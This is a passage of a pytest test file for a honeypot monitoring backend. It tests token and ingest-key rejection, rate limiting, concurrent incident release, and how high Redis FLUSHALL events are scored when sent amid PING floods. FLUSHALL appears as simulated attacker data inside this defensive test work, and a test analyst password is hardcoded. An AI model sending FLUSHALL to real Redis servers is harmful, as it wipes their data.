        assert r1["incident"]["id"] == r2["incident"]["id"]

        conn = get_connection()
        try:
            open_count = conn.execute(
                """
                SELECT COUNT(*) FROM incidents
                WHERE source_ip = ?
                  AND status IN ('pending_approval', 'auto_quarantined', 'quarantined')
                """,
                (target_ip,),
            ).fetchone()[0]
            assert open_count == 1
        finally:
            conn.close()


def test_non_ascii_bearer_token_and_ingest_key_return_401(
    api_client: TestClient,
) -> None:
    from fastapi import HTTPException

    from backend.auth import verify_ingest_key, verify_token

    # Non-ASCII signing input & signature raise ValueError (mapped to 401 by get_current_user)
    with pytest.raises(ValueError, match="Malformed token"):
        verify_token("héader.pàyload.sig")
    with pytest.raises(ValueError, match="Invalid token signature"):
        verify_token("hdr.pld.síg")

    # Non-ASCII ingest key raises HTTP 401 (never TypeError / 500)
    with pytest.raises(HTTPException) as exc_info:
        verify_ingest_key(x_hmg_ingest_key="kéy-non-ascii")
    assert exc_info.value.status_code == 401

    # End-to-end HTTP check with raw latin-1 non-ASCII header bytes -> 401 (not 500)
    bearer_resp = api_client.get(
        "/api/auth/me",
        headers=[(b"authorization", b"Bearer hdr.pld.s\xe9g")],
    )
    assert bearer_resp.status_code == 401

    ingest_resp = api_client.post(
        "/api/events",
        headers=[(b"x-hmg-ingest-key", b"k\xe9y-non-ascii")],
        json={
            "source_ip": "10.10.10.10",
            "source_port": 59999,
            "target_ip": "10.10.10.1",
            "target_port": 8088,
            "honeypot_service": "http_decoy",
            "event_type": "http_probe",
            "details": {"method": "GET", "path": "/"},
        },
    )
    assert ingest_resp.status_code == 401


def test_redis_65_pings_and_110_pings_do_not_bypass_flushall(
    api_client: TestClient,
) -> None:
    from backend.db import get_connection
    from backend.engine import process_event
    from backend.models import HoneypotEventIn

    analyst_headers = _login_headers(
        api_client, username="analyst", password="hmg-analyst-2026"
    )

    # Part A: 65 PINGs (hits 60/60s cap) + FLUSHALL (redis_destructive) MUST still block
    ip_a = "10.10.10.140"
    statuses: list[int] = []
    for i in range(65):
        r = api_client.post(
            "/api/events",
            headers=INGEST_HEADERS,
            json={
                "source_ip": ip_a,
                "source_port": 60000 + i,
                "target_ip": "10.10.10.1",
                "target_port": 6379,
                "honeypot_service": "redis_decoy",
                "event_type": "redis_probe",
                "details": {"command": "PING", "arg_count": 0},
            },
        )
        statuses.append(r.status_code)
    assert 429 in statuses

    flush_resp = api_client.post(
        "/api/events",
        headers=INGEST_HEADERS,
        json={
            "source_ip": ip_a,
            "source_port": 60099,
            "target_ip": "10.10.10.1",
            "target_port": 6379,
            "honeypot_service": "redis_decoy",
            "event_type": "redis_destructive",
            "details": {"command": "FLUSHALL", "arg_count": 0},
        },
    )
    assert flush_resp.status_code == 201
    assert flush_resp.json()["risk_score"] >= 70
    assert flush_resp.json()["risk_tier"] == "high"
    assert flush_resp.json()["incident"]["status"] == "auto_quarantined"

    # Part B: Auto-block OFF + FLUSHALL followed by 110 PINGs keeps incident high
    api_client.post(
        "/api/protection", headers=analyst_headers, json={"auto_block": False}
    )
    ip_b = "10.10.10.141"
    flush_b = process_event(
        HoneypotEventIn(
            source_ip=ip_b,
            source_port=60200,
            target_ip="10.10.10.1",
            target_port=6379,
            honeypot_service="redis_decoy",
            event_type="redis_destructive",
            details={"command": "FLUSHALL", "arg_count": 0},
            timestamp="2026-12-27T10:15:00Z",
        )
    )
    assert flush_b["risk_score"] >= 70

    conn = get_connection()
    try:
        with conn:
            for i in range(110):
                mm = 15 + ((i + 1) // 60)
                ss = (i + 1) % 60
                conn.execute(
                    """
                    INSERT INTO events (
                        timestamp, source_ip, source_port, target_ip, target_port,
                        protocol, honeypot_service, event_type, severity,
                        details_json, incident_id
                    )
                    VALUES (?, ?, ?, '10.10.10.1', 6379, 'tcp',
                            'redis_decoy', 'redis_probe', 'high',
                            '{"command":"PING","arg_count":0}', NULL)
                    """,
                    (f"2026-12-27T10:{mm:02d}:{ss:02d}Z", ip_b, 61000 + i),
                )
    finally:
        conn.close()

    after_flood = process_event(
        HoneypotEventIn(
            source_ip=ip_b,
            source_port=61200,
            target_ip="10.10.10.1",
            target_port=6379,
            honeypot_service="redis_decoy",
            event_type="redis_probe",
            details={"command": "PING", "arg_count": 0},
            timestamp="2026-12-27T10:17:30Z",
        )
    )
    assert after_flood["risk_tier"] == "high"
    assert after_flood["risk_score"] >= 70
    assert after_flood["incident"]["status"] == "pending_approval"


def test_concurrent_manual_release_does_not_resurrect_incident(
    api_client: TestClient,
) -> None:
    import threading
    from concurrent.futures import ThreadPoolExecutor

    from backend.auth import AuthUser
    from backend.db import get_connection
    from backend.engine import process_event
    from backend.models import HoneypotEventIn

    owner_user = AuthUser(actor="owner:clinic-staff", role="owner")
    ip = "10.10.10.155"

    # Seed an auto-quarantined incident
    r = process_event(
        HoneypotEventIn(
            source_ip=ip,
            source_port=62000,
            target_ip="10.10.10.1",
            target_port=6379,
            honeypot_service="redis_decoy",
            event_type="redis_destructive",
            details={"command": "FLUSHALL", "arg_count": 0},
            timestamp="2026-12-27T10:10:00Z",
        )
    )
    inc_id = r["incident"]["id"]
    assert r["incident"]["status"] == "auto_quarantined"

    barrier = threading.Barrier(2)

    def _run_release() -> dict[str, Any]:
        barrier.wait()
        return asyncio.run(main_module.manual_release(ip, user=owner_user))

    def _run_low_event() -> dict[str, Any]:
        barrier.wait()
        return process_event(
            HoneypotEventIn(
                source_ip=ip,
                source_port=62001,
                target_ip="10.10.10.1",
                target_port=8088,
                honeypot_service="http_decoy",
                event_type="http_probe",
                details={"method": "GET", "path": "/"},
                timestamp="2026-12-27T10:10:05Z",
            )
        )

    with ThreadPoolExecutor(max_workers=2) as pool:
        f_rel = pool.submit(_run_release)
        f_ev = pool.submit(_run_low_event)
        f_rel.result()
        f_ev.result()

    # The originally quarantined incident MUST stay released (never resurrected)
    conn = get_connection()
    try:
        row = conn.execute(
            "SELECT status FROM incidents WHERE id = ?", (inc_id,)
        ).fetchone()
        assert row["status"] == "released"
    finally:
        conn.close()


def test_redis_probe_flushall_normalized_and_survives_110_ping_flood(
    api_client: TestClient,
) -> None:
    from backend.db import get_connection
    from backend.engine import process_event
    from backend.models import HoneypotEventIn

    analyst_headers = _login_headers(
        api_client, username="analyst", password="hmg-analyst-2026"
    )
    api_client.post(
        "/api/protection", headers=analyst_headers, json={"auto_block": False}
    )

    ip = "10.10.10.165"
    # PING -> FLUSHALL (sent with event_type="redis_probe") -> 110 PINGs
    process_event(
        HoneypotEventIn(
            source_ip=ip,
            source_port=63000,
            target_ip="10.10.10.1",
            target_port=6379,
            honeypot_service="redis_decoy",
            event_type="redis_probe",
            details={"command": "PING", "arg_count": 0},
            timestamp="2026-12-27T17:30:00Z",
        )
    )
    flush_res = process_event(
        HoneypotEventIn(
            source_ip=ip,
            source_port=63001,
            target_ip="10.10.10.1",
            target_port=6379,
            honeypot_service="redis_decoy",
            event_type="redis_probe",
            details={"command": "FLUSHALL", "arg_count": 0},
            timestamp="2026-12-27T17:30:05Z",
        )
    )
    assert flush_res["risk_tier"] == "high"
    assert flush_res["risk_score"] >= 70

    conn = get_connection()
    try:
        stored_type = conn.execute(
            "SELECT event_type FROM events WHERE id = ?",
            (flush_res["event_id"],),
        ).fetchone()[0]
        assert stored_type == "redis_destructive"

        with conn:
            for i in range(110):
                mm = 30 + ((i + 10) // 60)
                ss = (i + 10) % 60
                conn.execute(
                    """
                    INSERT INTO events (
                        timestamp, source_ip, source_port, target_ip, target_port,
                        protocol, honeypot_service, event_type, severity,
                        details_json, incident_id
                    )
                    VALUES (?, ?, ?, '10.10.10.1', 6379, 'tcp',
                            'redis_decoy', 'redis_probe', 'high',
                            '{"command":"PING","arg_count":0}', NULL)
                    """,
                    (f"2026-12-27T17:{mm:02d}:{ss:02d}Z", ip, 63100 + i),
                )
    finally:
        conn.close()

    # Also verify /api/events bypasses rate limiting when redis_probe carries FLUSHALL
    after_flood = api_client.post(
        "/api/events",
        headers=INGEST_HEADERS,
        json={
            "source_ip": ip,
            "source_port": 63999,
            "target_ip": "10.10.10.1",
            "target_port": 6379,
            "honeypot_service": "redis_decoy",
            "event_type": "redis_probe",
            "details": {"command": "PING", "arg_count": 0},
            "timestamp": "2026-12-27T17:32:30Z",
        },
    )
    assert after_flood.status_code == 201
    assert after_flood.json()["risk_tier"] == "high"
    assert after_flood.json()["risk_score"] >= 70
    assert after_flood.json()["incident"]["status"] == "pending_approval"

    # Rate-limit bypass for redis_probe carrying FLUSHALL
    ip_rl = "10.10.10.166"
    for i in range(60):
        api_client.post(
            "/api/events",
            headers=INGEST_HEADERS,
            json={
                "source_ip": ip_rl,
                "source_port": 64000 + i,
                "target_ip": "10.10.10.1",
                "target_port": 6379,
                "honeypot_service": "redis_decoy",
                "event_type": "redis_probe",
                "details": {"command": "PING", "arg_count": 0},
            },
        )
    bypass = api_client.post(
        "/api/events",
        headers=INGEST_HEADERS,
        json={
            "source_ip": ip_rl,
            "source_port": 64099,
            "target_ip": "10.10.10.1",
            "target_port": 6379,
            "honeypot_service": "redis_decoy",
            "event_type": "redis_probe",
            "details": {"command": "FLUSHALL", "arg_count": 0},
        },
    )
    assert bypass.status_code == 201
    assert bypass.json()["risk_tier"] == "high"
    assert bypass.json()["risk_score"] >= 70



